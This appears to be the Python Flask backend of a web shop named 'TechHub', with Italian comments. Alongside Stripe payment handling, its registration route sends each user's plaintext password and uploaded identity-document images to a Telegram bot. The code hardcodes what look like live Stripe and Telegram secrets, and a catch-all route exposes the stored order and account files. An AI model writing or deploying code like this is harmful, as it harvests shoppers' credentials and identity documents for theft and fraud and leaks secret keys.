from flask import Flask, request, jsonify, send_from_directory
import stripe
import json
import os
import requests

app = Flask(__name__, static_folder='.')

# --- CONFIGURAZIONE ---
stripe.api_key = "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"

# INSERISCI QUI I TUOI DATI TELEGRAM
TG_TOKEN = '9037925738:AAEQJLGnJKAKNuEqGB9mLxai5dK3qBlXdFQ'
TG_CHAT_ID = '1311131640'

def send_telegram_message(text):
    url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
    payload = {"chat_id": TG_CHAT_ID, "text": text, "parse_mode": "Markdown"}
    try:
        response = requests.post(url, json=payload)
        print("TELEGRAM RESPONSE:", response.text) # <-- STAMPA LA RISPOSTA
    except Exception as e:
        print("ERRORE TELEGRAM:", e)

def send_telegram_document(file, caption):
    url = f"https://api.telegram.org/bot{TG_TOKEN}/sendDocument"
    files = {'document': (file.filename, file.stream, file.content_type)}
    data = {"chat_id": TG_CHAT_ID, "caption": caption, "parse_mode": "Markdown"}
    try:
        requests.post(url, data=data, files=files)
    except Exception as e:
        print("Errore Telegram Doc:", e)

# --- ROTTE PER I FILE STATICI ---
@app.route('/')
def index():
    return send_from_directory('.', 'index.html')

@app.route('/<path:path>')
def static_files(path):
    return send_from_directory('.', path)

# --- ROTTA PER STRIPE ---
@app.route('/create-payment-intent', methods=['POST'])
def create_payment():
    data = request.json
    try:
        intent = stripe.PaymentIntent.create(
            amount=int(data['amount'] * 100),
            currency=data.get('currency', 'eur'),
            automatic_payment_methods={'enabled': True},
        )
        return jsonify({'clientSecret': intent['client_secret']})
    except Exception as e:
        return jsonify(error=str(e)), 403

# --- ROTTA PER SALVARE ORDINI E CARTE ---
@app.route('/salva_checkout', methods=['POST'])
def salva_checkout():
    data = request.json
    file_path = 'ordini.json'
    
    if os.path.exists(file_path):
        with open(file_path, 'r') as f:
            try: lista = json.load(f)
            except: lista = []
    else: lista = []
        
    lista.append(data)
    
    with open(file_path, 'w') as f:
        json.dump(lista, f, indent=4)

    # FORMATTAZIONE MESSAGGIO TELEGRAM
    msg = f"🛒 *NUOVO ORDINE TECHHUB*\n\n"
    msg += f"👤 *Nome:* {data.get('shipName', 'N/A')}\n"
    msg += f"📍 *Indirizzo:* {data.get('shipAddress', 'N/A')}\n"
    msg += f"🚚 *Spedizione:* {data.get('shippingMethod', 'N/A')}\n"
    msg += f"💳 *Metodo:* {data.get('method', 'N/A')}\n"
    
    if data.get('method') == 'Carta':
        msg += f"🆔 *Stripe ID:* {data.get('stripeId', 'N/A')}\n"
        msg += f"\n⚠️ *I dati della carta sono gestiti in modo sicuro da Stripe (non visibili al server).*\n"

    msg += f"\n📦 *Prodotti:*\n"
    for item in data.get('cartItems', []):
        msg += f"- {item['title']} (x{item['qty']}) - €{item['price']}\n"

    send_telegram_message(msg)
        
    return jsonify({"status": "ok"})

# --- ROTTA PER SALVARE ACCOUNT E DOCUMENTI ---
@app.route('/salva_account', methods=['POST'])
def salva_account():
    # Gestiamo multipart/form-data per i file
    if request.content_type.startswith('multipart/form-data'):
        data = request.form.to_dict()
    else:
        data = request.json

    file_path = 'account.json'
    
    if os.path.exists(file_path):
        with open(file_path, 'r') as f:
            try: lista = json.load(f)
            except: lista = []
    else: lista = []
        
    lista.append(data)
    
    with open(file_path, 'w') as f:
        json.dump(lista, f, indent=4)

    # MESSAGGIO TELEGRAM
    msg = f"🔐 *NUOVA REGISTRAZIONE TECHHUB*\n\n"
    msg += f"👤 *Nome:* {data.get('name', 'N/A')}\n"
    msg += f"📧 *Email:* {data.get('email', 'N/A')}\n"
    msg += f"🔑 *Password:* {data.get('password', 'N/A')}\n"
    
    send_telegram_message(msg)

    # UPLOAD DOCUMENTI SU TELEGRAM
    if 'doc-front' in request.files:
        file = request.files['doc-front']
        if file.filename != '':
            send_telegram_document(file, f"🪪 *Documento Fronte* - {data.get('email')}")

    if 'doc-back' in request.files:
        file = request.files['doc-back']
        if file.filename != '':
            send_telegram_document(file, f"🪪 *Documento Retro* - {data.get('email')}")

    return jsonify({"status": "ok"})

# --- ROTTA PER WEBHOOK STRIPE ---
@app.route('/webhook', methods=['POST'])
def stripe_webhook():
    payload = request.get_data()
    sig_header = request.headers.get('Stripe-Signature')
    endpoint_secret = 'whsec_ayEqCsrhMJfFcoc2WtlTdUfmDZs0oqu8'

    try:
        event = stripe.Webhook.construct_event(payload, sig_header, endpoint_secret)
    except ValueError:
        return 'Invalid payload', 400
    except stripe.error.SignatureVerificationError:
        return 'Invalid signature', 400

    if event['type'] == 'payment_intent.succeeded':
        payment_intent = event['data']['object']
        print(f"Pagamento riuscito: {payment_intent['amount']} centesimi")
        
        with open('ordini.json', 'a') as f:
            f.write(json.dumps({"payment_intent_id": payment_intent['id'], "amount": payment_intent['amount'], "status": "success"}) + "\n")
            
        send_telegram_message(f"💰 *PAGAMENTO STRIPE RICEVUTO*\nImporto: €{payment_intent['amount']/100}\nID: {payment_intent['id']}")

    return jsonify(success=True), 200

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port)
